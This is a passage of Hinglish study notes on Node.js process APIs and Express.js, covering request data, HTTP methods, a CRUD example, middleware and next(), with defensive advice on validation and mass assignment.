Flags parse karne ke liye util.parseArgs() (util topic mein dekha tha).

process.execArgv;   // node ke apne flags, jaise ['--inspect', '--max-old-space-size=4096']
3. 🔐 process.env: environment variables (sabse zyada use ⭐)
process.env.PORT;          // '3000'   ⚠️ hamesha STRING (ya undefined)
process.env.NODE_ENV;      // 'production' | 'development'
process.env.DATABASE_URL;
process.env.PATH;          // system ka PATH

Kyun: secrets (DB password, API keys) code mein nahi, environment mein rakhte hain. Code Git pe jaata hai, secrets nahi.

// config.js: ek jagah sab env padho (singleton!)
const config = {
  port: Number(process.env.PORT) || 3000,          // string → number
  isProd: process.env.NODE_ENV === 'production',
  dbUrl: process.env.DATABASE_URL,
  debug: process.env.DEBUG === 'true',             // ⚠️ 'false' bhi truthy string hai!
};
if (!config.dbUrl) throw new Error('DATABASE_URL missing');   // startup pe hi fail karo
module.exports = config;

Set kaise karein (PowerShell):

$env:PORT=8080; node app.js

.env file se (Node 20.6+ built-in, dotenv package ki zarurat nahi):

node --env-file=.env app.js

.env ko .gitignore mein daalo. 🔐

4. 🖥️ stdin, stdout, stderr: input/output streams
process.stdout.write('Bina newline ke likho\n');   // console.log andar se yahi use karta hai
process.stderr.write('Error output\n');            // console.error yahan likhta hai
Stream	Type	console equivalent
stdin	Readable (keyboard / pipe se input)	–
stdout	Writable (normal output)	console.log
stderr	Writable (errors)	console.error

stdout aur stderr alag kyun? Taaki errors alag file mein ja sakein:

node app.js > output.log 2> errors.log

User se input lena:

const readline = require('node:readline/promises');
const rl = readline.createInterface({ input: process.stdin, output: process.stdout });
const name = await rl.question('Aapka naam? ');
console.log(`Hello ${name}`);
rl.close();

Pipe se data padhna:

Get-Content data.txt | node count-lines.js
let lines = 0;
for await (const chunk of process.stdin) lines += chunk.toString().split('\n').length - 1;
console.log('Lines:', lines);
5. 📊 Resources: memory, CPU, time
process.memoryUsage();
// {
//   rss:          50 MB,  ← poori RAM jo process le raha hai
//   heapTotal:    20 MB,  ← V8 heap ka size
//   heapUsed:     15 MB,  ← heap mein asli use (memory leak yahan dikhta hai)
//   external:      2 MB,  ← C++ objects (Buffers etc.)
//   arrayBuffers:  1 MB   ← Buffers / ArrayBuffers
// }
process.cpuUsage();        // { user, system } microseconds mein
process.uptime();          // app kitne SECONDS se chal rahi hai
process.resourceUsage();   // detailed: memory, file reads, context switches...

Exact time naapna: Date.now() sirf milliseconds deta hai, aur system clock badalne se gadbad ho sakti hai.

const start = process.hrtime.bigint();      // nanoseconds, monotonic (clock change ka asar nahi)
await doWork();
const ms = Number(process.hrtime.bigint() - start) / 1e6;
console.log(`Took ${ms.toFixed(2)} ms`);

(performance.now() bhi global hai aur same kaam karta hai.)

Real use: memory leak monitor

setInterval(() => {
  const mb = Math.round(process.memoryUsage().heapUsed / 1024 / 1024);
  console.log(`Heap: ${mb} MB`);   // lagataar badhta jaaye → leak 🚨
}, 10_000).unref();                // unref = yeh timer app ko zinda nahi rakhega
6. ⏹️ Program control: band karna
process.exit(0);        // turant band, 0 = success
process.exit(1);        // 1 (ya non-zero) = failure → CI/Docker/PM2 ko pata chalta hai ki fail hua
process.exitCode = 1;   // ✅ code set karo, lekin baaki kaam (logs, pending writes) poora hone do
process.kill(pid, 'SIGTERM');   // doosre process ko signal bhejo
process.abort();        // turant crash + core dump (debugging)

⚠️ process.exit() trap: yeh turant band karta hai. Pending async kaam, jaise log file mein likhna ya DB write, adhoora reh sakta hai.

// ❌ Log likhne se pehle hi band ho sakta hai
logger.error('Failed');
process.exit(1);

// ✅ Code set karo, Node khud band hoga jab kaam khatam ho
logger.error('Failed');
process.exitCode = 1;
7. ⚡ process.nextTick()
process.nextTick(() => console.log('nextTick'));
Promise.resolve().then(() => console.log('promise'));
setTimeout(() => console.log('timeout'), 0);
console.log('sync');
sync
nextTick     ← current kaam ke turant baad, promises se BHI pehle
promise
timeout
nextTick queue sabse pehle khaali hoti hai, promise microtasks se bhi pehle
⚠️ Recursive nextTick event loop ko bhookha (starve) kar sakta hai, kyunki I/O kabhi chalega hi nahi
Zyada tar cases mein queueMicrotask() ya setImmediate() better hain
8. 🔔 process ke events
process.on('exit', (code) => {
  console.log('Exit code:', code);           // ⚠️ yahan sirf SYNC code chalta hai
});

process.on('beforeExit', () => {
  // event loop khaali ho gaya; yahan async kaam schedule kar sakte ho
});

process.on('SIGINT', () => shutdown('SIGINT'));     // Ctrl+C
process.on('SIGTERM', () => shutdown('SIGTERM'));   // docker stop / Kubernetes / PM2

process.on('unhandledRejection', (reason) => {
  console.error('Unhandled promise rejection:', reason);   // .catch bhool gaye
});

process.on('uncaughtException', (err) => {
  console.error('Uncaught error:', err);
  process.exit(1);                           // log karo aur band karo: app ki state ab bharosemand nahi
});

process.on('warning', (w) => console.warn(w.name, w.message));   // deprecation, MaxListeners...

Graceful shutdown (production pattern ⭐):

const server = app.listen(3000);

async function shutdown(signal) {
  console.log(`${signal} mila, band kar rahe hain...`);
  server.close(async () => {          // nayi requests lena band, chal rahi poori hone do
    await db.disconnect();            // DB connections band
    console.log('Clean exit ✅');
    process.exit(0);
  });
  setTimeout(() => process.exit(1), 10_000).unref();   // 10 sec mein na hua to zabardasti band
}
process.on('SIGINT', shutdown);
process.on('SIGTERM', shutdown);

Windows note: SIGINT (Ctrl+C) Windows pe kaam karta hai, lekin SIGTERM jaise signals Windows pe Linux jaisa behave nahi karte. Production servers zyada tar Linux hote hain.
```


## Express.js

# What is Express js
Express.js is a lightweight and flexible web framework for Node.js used to build web servers and REST APIs, providing features such as routing, middleware, and request-response handling.
```js


REST API ek tareeka (set of rules) hai jisse client (React app, mobile app, Postman) aur server (Node.js backend) HTTP ke through data ka len-den karte hain, aksar JSON format mein.

API = Application Programming Interface, yaani do software ke beech baat karne ka darwaza / menu.


REST = REpresentational State Transfer. Yeh 2000 mein Roy Fielding ne diya ek architectural style hai (koi library ya protocol nahi), jiske kuch rules hain. Jo API in rules ko follow kare, use RESTful API kehte hain.


Core idea: sab kuch ek resource hai (user, product, order), har resource ka ek URL hota hai, aur us pe HTTP methods se kaam hota hai.



Resource = koi bhi "cheez" jiske baare mein data hai. URL mein noun (sangya) hota hai, verb (kriya) nahi.


const express = require("express");

const app = express();

app.use(express.json());

app.get("/", (req, res) => {
  res.send("Hello Express!");
});

app.listen(3000, () => {
  console.log("Server running on port 3000");
});
```
# how to read  Request body  in express ?
Express provides built-in body-parsing middleware. You must register it before your route handlers — without it, req.body is undefined.
**Express**
```js
// For parsing application/json (JSON payloads)
app.use(express.json());
// For parsing application/x-www-form-urlencoded (HTML form submissions)
app.use(express.urlencoded({ extended: true })); 

// Then:
app.post("/users", (req, res) => {
// Access the parsed body object
  console.log(req.body);
});

// req.params → URL parameters
// req.query  → Query parameters
// req.body   → Request body
req.params.id     // 10
req.query.active  // true
req.body          // JSON data
```
# Route parameters?
Route parameters are dynamic values defined in a URL path using :, used to identify a specific resource.
```js
// GET /users/101/posts/5
app.get("/users/:userId/posts/:postId", (req, res) => {
  console.log(req.params); // { userId: "101", postId: "5" }  (always strings)
});
```

# Query parameters?
Query parameters are key-value pairs added to the URL after ?, commonly used for filtering, searching, sorting, or pagination.
```js
// GET /products?category=laptop&sort=price
app.get("/products", (req, res) => {
  console.log(req.query); // { category: "laptop", sort: "price" }
});
```

# req.params vs req.query vs req.body
These  are the common way to recieving data  from the client:

req.params contains values captured from dynamic parameters defined in the URL path.
```js
GET /users/101

app.get("/users/:id", (req, res) => {
  console.log(req.params.id); // "101"
});
```
req.query contains key-value data sent in the URL after ?, commonly used for filtering, searching, sorting, and pagination.
```js
GET /users?page=2&limit=10

app.get("/users", (req, res) => {
  console.log(req.query); // { page: "2", limit: "10" }
});
```
req.body contains data sent by the client in the HTTP request body, commonly used with POST, PUT, and PATCH requests.
```js
// POST /users   body: { "name": "Priti", "age": 25 }
app.use(express.json());
app.post("/users", (req, res) => {
  console.log(req.body); // { name: "Priti", age: 25 }
});






Ek request mein teeno 🧩
PATCH /api/users/42/orders/7?notify=true&lang=hi HTTP/1.1
Content-Type: application/json

{ "status": "shipped", "trackingId": "TRK123" }
app.use(express.json());   // body padhne ke liye zaroori

app.patch('/api/users/:userId/orders/:orderId', (req, res) => {
  console.log(req.params);  // { userId: '42', orderId: '7' }
  console.log(req.query);   // { notify: 'true', lang: 'hi' }
  console.log(req.body);    // { status: 'shipped', trackingId: 'TRK123' }
  res.json({ ok: true });
});
/api/users/42/orders/7  ?notify=true&lang=hi        { "status": "shipped", ... }
          └┬┘      └┬┘   └────────┬────────┘          └──────────┬──────────┘
       req.params           req.query                        req.body
       (kaunsa?)        (kaise? extra options)            (kya data?)
2. req.params: route parameters 🎯

Kya hai: URL ke path ka hissa, jise route mein :naam se define karte ho.
Kaam: kaunsa resource chahiye (aksar ID).

app.get('/users/:id', (req, res) => {
  req.params.id;        // GET /users/42 → '42'
});

app.get('/blog/:year/:slug', (req, res) => {
  req.params;           // GET /blog/2026/node-streams → { year: '2026', slug: 'node-streams' }
});

Properties:

✅ Required: /users/:id route /users pe match hi nahi karega
✅ Naam route mein jo likha wahi (:userId → req.params.userId)
⚠️ Hamesha string: '42', number nahi
const id = Number(req.params.id);
if (!Number.isInteger(id)) return res.status(400).json({ error: 'Invalid id' });
3. req.query: query parameters 🔍

Kya hai: URL mein ? ke baad key=value pairs, & se alag.
Kaam: filter, search, sort, pagination, yaani optional settings.

// GET /products?category=shoes&sort=price&page=2
app.get('/products', (req, res) => {
  const { category, sort = 'newest', page = '1' } = req.query;   // default values
  // category → 'shoes', sort → 'price', page → '2'
});

Properties:

✅ Optional: /products aur /products?category=shoes dono same route pe aate hain
✅ Route mein define nahi karna padta. Jo aaye, woh req.query mein
⚠️ Values strings hoti hain, aur same key kai baar aaye to array:
// GET /products?tag=sale&tag=new&page=2&inStock=false
req.query;   // { tag: ['sale', 'new'], page: '2', inStock: 'false' }

// ⚠️ Trap: 'false' string truthy hai!
if (req.query.inStock) { }              // ❌ 'false' bhi true maana jaayega
const inStock = req.query.inStock === 'true';   // ✅
const page = Math.max(1, Number(req.query.page) || 1);
⚠️ Missing ho to undefined, isliye default value do
4. req.body: request body 📦

Kya hai: URL ke bahar, request ke andar bheja gaya data. Aksar JSON, ya form data.
Kaam: naya resource banana ya update karna: asli content.

app.use(express.json());                          // JSON body → req.body
app.use(express.urlencoded({ extended: true }));  // HTML form body → req.body

app.post('/users', (req, res) => {
  const { name, email, password } = req.body;    // { name: 'Vinay', email: '...', password: '...' }
});

⚠️ Sabse common bug (interview trap 🏆): express.json() lagana bhool gaye:

app.post('/users', (req, res) => {
  console.log(req.body);   // ❌ undefined (Express 5), ya {} (Express 4)
});

Body ek stream hoti hai (stream topic yaad hai?), aur Express use khud parse nahi karta. express.json() middleware stream padhke JSON parse karta hai aur req.body mein daalta hai.

Doosri baatein:

Client ko Content-Type: application/json header bhejna padta hai, warna express.json() body ko ignore karega
✅ Types bach jaate hain (JSON): { "price": 499, "active": true } → number aur boolean ✅. Params/query mein sab string hota hai
✅ Bada / nested data bhej sakte ho (objects, arrays). URL ki length limit hoti hai, body ki itni nahi
⚠️ GET request mein body mat bhejo, kyunki bahut saare tools, proxies aur caches use ignore kar dete hain
File upload ke liye multipart/form-data + multer middleware





🔐 Security rule: password, token, card number kabhi query mein mat daalo.

❌ GET /login?email=v@x.com&password=secret123
URL server logs, browser history, proxy logs aur Referer header mein save ho jaata hai, matlab password sab jagah likha jaayega. Body mein bhejo (HTTPS ke saath).

7. ⚠️ Validation: teeno pe bharosa mat karo
Teeno user ke haath mein hain. Koi bhi kuch bhi bhej sakta hai:

// ❌ Body seedha DB mein daal di
await User.create(req.body);
// Hacker bhej sakta hai: { "name": "x", "role": "admin" } → khud admin ban gaya 😱 (mass assignment)

// ✅ Sirf allowed fields lo, aur validate karo
const { name, email } = req.body;
if (typeof name !== 'string' || !email?.includes('@')) {
  return res.status(400).json({ error: 'Invalid input' });
}
await User.create({ name, email, role: 'user' });
Real projects mein validation ke liye zod ya joi library use karte hain:

const { z } = require('zod');
const querySchema = z.object({
  page: z.coerce.number().int().min(1).default(1),   // '2' → 2
  sort: z.enum(['price', 'newest']).default('newest'),
});
const { page, sort } = querySchema.parse(req.query);
8. Bonus: req.headers
Ek chautha jagah bhi hai: headers, meta information ke liye:

req.headers.authorization;       // 'Bearer eyJhbGci...'   ← auth token yahan
req.headers['content-type'];     // 'application/json'
req.get('User-Agent');           // browser / app ki info


"All three carry client data, but from different parts of the request. req.params holds route parameters, named segments of the URL path that we declare in the route, like :id in /users/:id. They identify which resource we want and are required for the route to match. req.query holds query string parameters after the ?, like ?category=shoes&page=2. They aren't declared in the route, are optional, and are used for filtering, searching, sorting and pagination; repeated keys become arrays. Both params and query values are always strings, so I convert and validate them. req.body is the request payload, usually JSON in POST, PUT or PATCH requests, used for creating or updating data. It's only populated after a body-parsing middleware like express.json(), and it keeps JSON types and can hold large nested data. Since URLs end up in logs and browser history, sensitive data like passwords always goes in the body over HTTPS, and auth tokens go in headers. And all three are user input, so I validate them and only pick allowed fields to avoid mass assignment."
```

# GET vs POST?
GET is an HTTP method used to retrieve data from the server. Its request body is generally not used for sending data; parameters are commonly sent through the URL/query string.
```js
GET /users

app.get("/users", (req, res) => {
  res.json({ message: "Get users" });
});
```
POST is an HTTP method used to send data to the server, commonly to create a new resource or trigger an operation.
```js
POST /users
app.post("/users", (req, res) => {
  console.log(req.body);

  res.json({
    message: "User created",
    data: req.body
  });
});
```
# PUT vs PATCH?
PUT → Complete replacement | PATCH → Partial update

PUT is an HTTP method used to completely replace or update a resource with the representation sent in the request.
```js


PUT vs PATCH 

Product abhi hai: { "name": "Shoes", "price": 999, "stock": 10 }

PATCH /api/products/7
{ "price": 499 }
→ { "name": "Shoes", "price": 499, "stock": 10 }     ✅ sirf price badla

PUT /api/products/7
{ "price": 499 }
→ { "price": 499 }                                    ⚠️ poora replace: name aur stock gaye!

PUT = poora object bhejo. PATCH = sirf jo badalna hai.

////////
PUT /users/10
app.put("/users/:id", (req, res) => {
  console.log(req.params.id);
  console.log(req.body);

  res.json({
    message: "User completely updated"
  });
});
```
PATCH is an HTTP method used to partially update an existing resource.
```js
PATCH /users/10

app.patch("/users/:id", (req, res) => {
  console.log(req.params.id);
  console.log(req.body);

  res.json({
    message: "User partially updated"
  });
});
```

# DELETE request?
DELETE is an HTTP method used to request the removal of a specified resource from the server.
```js
DELETE /users/10
Delete user whose ID = 10
app.delete("/users/:id", (req, res) => {
  console.log(req.params.id);

  res.json({
    message: "User deleted"
  });
});
```


```js
const express = require('express');
const app = express();
app.use(express.json());   // JSON body padhne ke liye

let products = [
  { id: 1, name: 'Shoes', price: 999, stock: 10 },
  { id: 2, name: 'T-shirt', price: 499, stock: 25 },
];
let nextId = 3;

// 📖 GET /api/products?search=sh&sort=price → list (filter + sort)
app.get('/api/products', (req, res) => {
  let result = [...products];
  if (req.query.search) {
    result = result.filter((p) => p.name.toLowerCase().includes(req.query.search.toLowerCase()));
  }
  if (req.query.sort === 'price') result.sort((a, b) => a.price - b.price);
  res.status(200).json(result);
});

// 📖 GET /api/products/1 → ek product
app.get('/api/products/:id', (req, res) => {
  const product = products.find((p) => p.id === Number(req.params.id));
  if (!product) return res.status(404).json({ error: 'Product not found' });
  res.json(product);
});

// ➕ POST /api/products → naya banao
app.post('/api/products', (req, res) => {
  const { name, price, stock = 0 } = req.body;
  if (!name || typeof price !== 'number') {
    return res.status(400).json({ error: 'name and numeric price are required' });
  }
  const product = { id: nextId++, name, price, stock };
  products.push(product);
  res.status(201).location(`/api/products/${product.id}`).json(product);
});

// 🔄 PUT /api/products/1 → poora replace
app.put('/api/products/:id', (req, res) => {
  const index = products.findIndex((p) => p.id === Number(req.params.id));
  if (index === -1) return res.status(404).json({ error: 'Product not found' });
  const { name, price, stock } = req.body;
  if (!name || typeof price !== 'number' || typeof stock !== 'number') {
    return res.status(400).json({ error: 'PUT needs name, price and stock' });
  }
  products[index] = { id: products[index].id, name, price, stock };
  res.json(products[index]);
});

// ✏️ PATCH /api/products/1 → kuch fields badlo
app.patch('/api/products/:id', (req, res) => {
  const product = products.find((p) => p.id === Number(req.params.id));
  if (!product) return res.status(404).json({ error: 'Product not found' });
  const { name, price, stock } = req.body;          // sirf allowed fields
  if (name !== undefined) product.name = name;
  if (price !== undefined) product.price = price;
  if (stock !== undefined) product.stock = stock;
  res.json(product);
});

// 🗑️ DELETE /api/products/1
app.delete('/api/products/:id', (req, res) => {
  const index = products.findIndex((p) => p.id === Number(req.params.id));
  if (index === -1) return res.status(404).json({ error: 'Product not found' });
  products.splice(index, 1);
  res.status(204).end();                             // body nahi
});

app.listen(3000, () => console.log('API on http://localhost:3000'));
```


# What is Middleware  ?
Middleware is a function in Express.js that executes between the incoming request and the final response, and it can access req, res, and next() to process the request or pass control to the next middleware/route handler.

Middleware can modify the request/response, perform tasks like authentication or logging, end the request, or call next() to continue the request pipeline.

```js
Middleware ek function hai jo request aur final response ke beech chalta hai. Woh request ko dekh sakta hai, badal sakta hai, rok sakta hai, ya aage bhej sakta hai (next()).

function myMiddleware(req, res, next) {
  // 1. req / res ke saath kuch karo
  next();   // 2. agle function ko aage bhejo
}

Express mein har cheez middleware hi hai: express.json(), cors(), auth check, aur aapka route handler bhi.

const express = require('express');
const app = express();

app.use((req, res, next) => {                 // middleware 1
  console.log(`${req.method} ${req.url}`);
  next();
});

app.use(express.json());                      // middleware 2: body parse

app.get('/hello', (req, res) => {             // route handler (last middleware)
  res.send('Hello!');
});

app.listen(3000);

// Order bahut important hai. Express middleware usi order mein chalata hai jis order mein app.use likha. ⚠️

Middleware ke types
🅰️ Application-level: saari requests pe
app.use(logger);                     // har route pe
app.use('/api', apiLimiter);         // sirf /api se shuru hone wale routes pe
🅱️ Route-specific: sirf ek route pe
app.get('/dashboard', requireLogin, (req, res) => { ... });
app.delete('/users/:id', requireLogin, requireRole('admin'), deleteUser);   // kai middleware, ek ke baad ek
🅲 Router-level: ek group pe
const adminRouter = express.Router();
adminRouter.use(requireLogin, requireRole('admin'));   // is router ke SAARE routes protected
adminRouter.get('/stats', getStats);
adminRouter.delete('/users/:id', deleteUser);

app.use('/admin', adminRouter);
🅳 Built-in (Express ke saath aate hain)
app.use(express.json());                          // JSON body → req.body
app.use(express.urlencoded({ extended: true }));  // HTML form → req.body
app.use(express.static('public'));                // public/ folder ki files serve
🅴 Third-party (npm se)
const cors = require('cors');
const helmet = require('helmet');
const morgan = require('morgan');

app.use(helmet());                                   // security headers
app.use(cors({ origin: 'https://myapp.com' }));      // doosre domain se requests allow
app.use(morgan('dev'));                              // request logs
// multer → file upload, express-rate-limit → rate limiting, cookie-parser → cookies
🅵 Error-handling middleware: 4 arguments ⚠️
app.use((err, req, res, next) => {        // ← (err, req, res, next): 4 params
  console.error(err);
  res.status(err.status || 500).json({ error: err.message || 'Something went wrong' });
});

Express isse sirf parameters ki ginti (4) se pehchaanta hai. Ise sabse end mein rakho, saare routes ke baad.

5. Custom middleware ke real examples 🛠️
a) Logger with timing ⏱️
function requestLogger(req, res, next) {
  const start = process.hrtime.bigint();
  res.on('finish', () => {                                  // response bhejne ke BAAD
    const ms = Number(process.hrtime.bigint() - start) / 1e6;
    console.log(`${req.method} ${req.originalUrl} → ${res.statusCode} (${ms.toFixed(1)} ms)`);
  });
  next();
}
app.use(requestLogger);
// GET /api/products → 200 (12.4 ms)
b) Authentication (JWT) 🔐
const jwt = require('jsonwebtoken');

function requireLogin(req, res, next) {
  const header = req.headers.authorization || '';
  const token = header.startsWith('Bearer ') ? header.slice(7) : null;

  if (!token) return res.status(401).json({ error: 'Login required' });   // ❌ ROKA, next nahi

  try {
    req.user = jwt.verify(token, process.env.JWT_SECRET);   // ✅ req mein user JODA
    next();                                                   // aage bhejo
  } catch {
    res.status(401).json({ error: 'Invalid or expired token' });
  }
}

app.get('/profile', requireLogin, (req, res) => {
  res.json({ message: `Hello ${req.user.name}` });   // req.user middleware ne diya
});
c) Authorization: factory middleware (options ke saath) 🛡️

Factory function wala topic yaad hai? Middleware ko options dene ho to function jo middleware return kare:

function requireRole(...roles) {
  return (req, res, next) => {
    if (!roles.includes(req.user?.role)) {
      return res.status(403).json({ error: 'Forbidden' });   // 401 vs 403 yaad hai?
    }
    next();
  };
}

app.delete('/users/:id', requireLogin, requireRole('admin'), deleteUser);
app.get('/reports', requireLogin, requireRole('admin', 'manager'), getReports);

express.json(), cors(), helmet() bhi isi tarah factories hain, isliye () lagate ho.

d) Validation
const validate = (schema) => (req, res, next) => {
  const result = schema.safeParse(req.body);
  if (!result.success) return res.status(400).json({ errors: result.error.issues });
  req.body = result.data;   // saaf, validated data
  next();
};

app.post('/products', validate(productSchema), createProduct);
6. next() ke 3 roop
next();          // ✅ agle middleware pe jao
next(err);       // ❌ seedha ERROR handler pe jao (beech ke saare normal middleware skip)
next('route');   // ↪️ is route ke baaki handlers skip, agle matching route pe jao
app.get('/users/:id', async (req, res, next) => {
  try {
    const user = await db.findUser(req.params.id);
    if (!user) return res.status(404).json({ error: 'Not found' });
    res.json(user);
  } catch (err) {
    next(err);   // error handler ko de do
  }
});

Express 5 bonus: async handler mein rejected promise khud next(err) ban jaata hai, to try/catch kam likhna padta hai. Express 4 mein yeh nahi hota; wahan try/catch ya express-async-errors jaise helpers chahiye.





⚠️ Common bugs (interview mein poochte hain 🏆)
Bug 1: next() bhool gaye → request latak gayi
app.use((req, res, next) => {
  console.log('Request aayi');
  // ❌ next() nahi, response bhi nahi → browser loading... loading... (timeout)
});
Bug 2: response ke baad bhi next() / doosra response
app.use((req, res, next) => {
  if (!req.headers.authorization) {
    res.status(401).send('No token');
    // ❌ return bhool gaye → neeche wala next() bhi chala
  }
  next();
});
// 💥 Error: Cannot set headers after they are sent to the client
Fix: return res.status(401).send(...). Response bhejte waqt return lagao.

Bug 3: galat order
app.post('/users', (req, res) => {
  console.log(req.body);   // ❌ undefined: json() abhi chala hi nahi
});
app.use(express.json());   // route ke BAAD likha
// ✅ Sahi order
app.use(helmet());          // 1. security
app.use(cors());            // 2. CORS
app.use(express.json());    // 3. body parsing
app.use(requestLogger);     // 4. logging
app.use('/api', apiRoutes); // 5. routes
app.use(notFound);          // 6. 404 (koi route match nahi hua)
app.use(errorHandler);      // 7. error handler: hamesha LAST
Bug 4: error handler mein 3 hi parameters
app.use((err, req, res) => { ... });   // ❌ 3 params → Express ise normal middleware samjhega
app.use((err, req, res, next) => { ... });   // ✅ 4 params (next use na karo, phir bhi likho)
8. 404 aur error handler (poora pattern)
// Saare routes ke baad
app.use((req, res) => {
  res.status(404).json({ error: `Route ${req.method} ${req.originalUrl} not found` });
});

app.use((err, req, res, next) => {
  console.error(err);
  const status = err.status || 500;
  res.status(status).json({
    error: status === 500 ? 'Internal server error' : err.message,   // 500 pe andar ki details mat dikhao
  });
});
```
# Built-in  middleware
Built-in middleware is middleware provided by Express itself for common request-processing tasks, such as parsing JSON and URL-encoded data.

```js
GET /users

const express = require("express");

const app = express();
app.use(express.json()); // built-in middleware:
app.use(express.urlencoded({ extended: true }));// built-in middleware:

const cors = require("cors");// third party  use npm js 
app.use(cors());
app.use((req, res, next) => {
  console.log(req.method, req.url);
  next();
});

app.get("/users", (req, res) => {
  res.send("Users");
});

app.listen(3000);
```
# Application-level middleware?
Application-level middleware is middleware attached directly to the Express application using app.use() or app.METHOD(), and it can run for multiple routes or specific routes.

Custom middleware is a developer-defined Express middleware function created to perform application-specific tasks such as logging, authentication, validation, or request modification.

```js
const authMiddleware = (req, res, next) => {
  const token = req.headers.authorization;

  if (!token) {
    return res.status(401).json({
      message: "Unauthorized"
    });
  }

  next();
};

app.get("/profile", authMiddleware, (req, res) => {
  res.json({
    message: "Welcome to profile"
  });
});
```
```js
app.use((req, res, next) => {
  req.user = {
    name: "Priti",
    role: "admin"
  };

  next();
});

app.get("/dashboard", (req, res) => {
  console.log(req.user);

  res.send("Dashboard");
});
```

# Middleware execution  order?
Express middleware follows a sequential execution model: middleware runs in the order it is registered, and next() passes control to the next middleware or route handler.
```js
// Express middleware executes in the order in which it is registered in the code, from top to bottom.
const express = require("express");

const app = express();

app.use((req, res, next) => {
  console.log("Middleware 1");
  next(); //next() is an Express function used inside middleware to pass control to the next middleware or route handler.
});

app.use((req, res, next) => {
  console.log("Middleware 2");
  next();
});

app.get("/", (req, res) => {
  console.log("Route Handler");
  res.send("Hello");
});

app.listen(3000);
```

# What is next()  in Express ?
next() is a function provided by Express middleware that passes control from the current middleware to the next middleware or route handler in the request-response cycle.


```js
next is a function Express gives to every middleware. Calling it tells Express: "I'm done here, run the next middleware or route handler in the chain."

app.use((req, res, next) => {
  console.log('Request received');
  next();   // hand control to the next function in the chain
});
// Express creates it and passes it in as the third argument, just as it passes req and res.

The four ways to call next
Call	What Express does
next()	Runs the next matching middleware or route
next(err)	Skips all normal middleware and jumps to the next error-handling middleware (err, req, res, next)
next('route')	Skips the remaining handlers of the current route and moves to the next route that matches
next('router')	Leaves the current router entirely and continues after it
next(): continue
function requireLogin(req, res, next) {
  if (!req.user) return res.status(401).json({ error: 'Login required' });
  next();   // logged in → continue to the route
}
next(err): report an error
app.get('/users/:id', async (req, res, next) => {
  try {
    const user = await db.findUser(req.params.id);
    res.json(user);
  } catch (err) {
    next(err);   // → goes straight to the error handler
  }
});

app.use((err, req, res, next) => {   // 4 parameters = error handler
  res.status(500).json({ error: 'Something went wrong' });
});

Any value other than 'route' or 'router' counts as an error, so next('oops') is treated as an error too.

next('route'): skip to the next matching route
app.get('/users/:id',
  (req, res, next) => {
    if (req.params.id === 'me') return next('route');   // skip the handler below
    next();
  },
  (req, res) => res.send(`User ${req.params.id}`)       // skipped for /users/me
);

app.get('/users/:id', (req, res) => res.send('Your own profile'));   // /users/me lands here

next('route') only works in middleware attached with app.get, app.post, router.get and so on, not in app.use.

next('router'): leave the router
const adminRouter = express.Router();
adminRouter.use((req, res, next) => {
  if (!req.user?.isAdmin) return next('router');   // skip every admin route
  next();
});
adminRouter.get('/dashboard', showAdminDashboard);

app.use('/', adminRouter);
app.get('/dashboard', showUserDashboard);   // non-admins end up here
3. Important behaviours (common interview traps 🏆)
a) next() does not stop your function

Calling next() runs the next middleware, but the rest of your function still executes afterwards:

app.use((req, res, next) => {
  if (!req.headers.authorization) {
    res.status(401).send('No token');
    // forgot `return`...
  }
  next();   // ...so this ALSO runs → the route tries to respond again
});
// 💥 Error [ERR_HTTP_HEADERS_SENT]: Cannot set headers after they are sent to the client

Fix: use return whenever you respond or call next in a branch:

if (!req.headers.authorization) return res.status(401).send('No token');
return next();
b) Call it exactly once

Calling next() twice runs the rest of the chain twice, which usually ends in the same "headers already sent" error.

c) Not calling it hangs the request
app.use((req, res, next) => {
  console.log('Got a request');
  // no next(), no response → the browser spins until it times out
});
d) Don't call next() after sending a response

Once you've sent a response, the request is finished. Calling next() afterwards hands it to handlers that may try to respond again.

e) next() doesn't return a promise

You can't await next() to run code "after" the rest of the chain, as you can in Koa. To act after the response is sent, listen for the response's finish event:

app.use((req, res, next) => {
  const start = Date.now();
  res.on('finish', () => console.log(`${req.method} ${req.url} took ${Date.now() - start} ms`));
  next();
});
f) Async errors

In Express 4, an error thrown inside an async handler is not passed to next automatically, so you must try/catch and call next(err). In Express 5, a rejected promise from a handler is passed to next(err) for you.

4. How Express implements next (simplified)

The idea fits in a few lines: keep an index into the list of middleware, and each call to next runs the next one.

function runMiddleware(stack, req, res) {
  let index = 0;

  function next(err) {
    const layer = stack[index++];
    if (!layer) return;                                   // end of the chain

    const isErrorHandler = layer.length === 4;            // (err, req, res, next)
    try {
      if (err) {
        if (isErrorHandler) layer(err, req, res, next);   // error → only error handlers run
        else next(err);                                   // skip normal middleware
      } else {
        if (!isErrorHandler) layer(req, res, next);       // normal flow
        else next();                                      // skip error handlers
      }
    } catch (e) {
      next(e);                                            // a thrown error becomes next(err)
    }
  }

  next();   // start with the first middleware
}

That's why Express recognises error handlers by their four parameters: it checks the function's length.


"next is the function Express passes as the third argument to every middleware. Express keeps an ordered stack of middleware and routes, and next() tells it to run the next matching one. A middleware must either send a response or call next, otherwise the request hangs. next(err) skips all regular middleware and jumps to the next error-handling middleware, the ones with four parameters. next('route') skips the remaining handlers of the current route and moves to the next matching route, and next('router') exits the current router. Calling next doesn't stop the rest of the function, so I return after sending a response or calling next to avoid 'headers already sent' errors, and it should be called only once. It doesn't return a promise, so code that must run after the response uses res.on('finish'). In Express 4 async errors must be passed to next(err) manually, while Express 5 does that automatically for rejected promises."
```



# Router-level middleware?
Router-level middleware is middleware attached to an Express Router instance using router.use() or router.METHOD(), and it is used to process requests for a specific group of routes.
```js

router-level middleware is middleware attached to an express.Router() instead of to the whole app, so it runs only for the routes inside that router.

First: what is express.Router()?

A router is a mini Express app. It has its own middleware and routes, but it can't listen on a port by itself. You mount it on the main app at a path.


// t lets you split a big app into feature files (users, products, orders, admin), each with its own middleware.
const express = require("express");

const router = express.Router();

const authMiddleware = (req, res, next) => {
  const token = req.headers.authorization;

  if (!token) {
    return res.status(401).json({
      message: "Unauthorized"
    });
  }

  next();
};

// Router-level middleware
router.use(authMiddleware);

router.get("/", (req, res) => {
  res.send("All users");
});

router.get("/profile", (req, res) => {
  res.send("User profile");
});

module.exports = router;

// server.js
const express = require("express");
const userRoutes = require("./userRoutes");

const app = express();

app.use("/api/users", userRoutes);

app.listen(3000);


project/
├── app.js
├── middleware/
│   └── auth.js
└── routes/
    ├── products.js   ← public
    └── admin.js      ← protected
middleware/auth.js

const jwt = require('jsonwebtoken');

function requireLogin(req, res, next) {
  const token = req.headers.authorization?.replace('Bearer ', '');
  if (!token) return res.status(401).json({ error: 'Login required' });
  try {
    req.user = jwt.verify(token, process.env.JWT_SECRET);
    next();
  } catch {
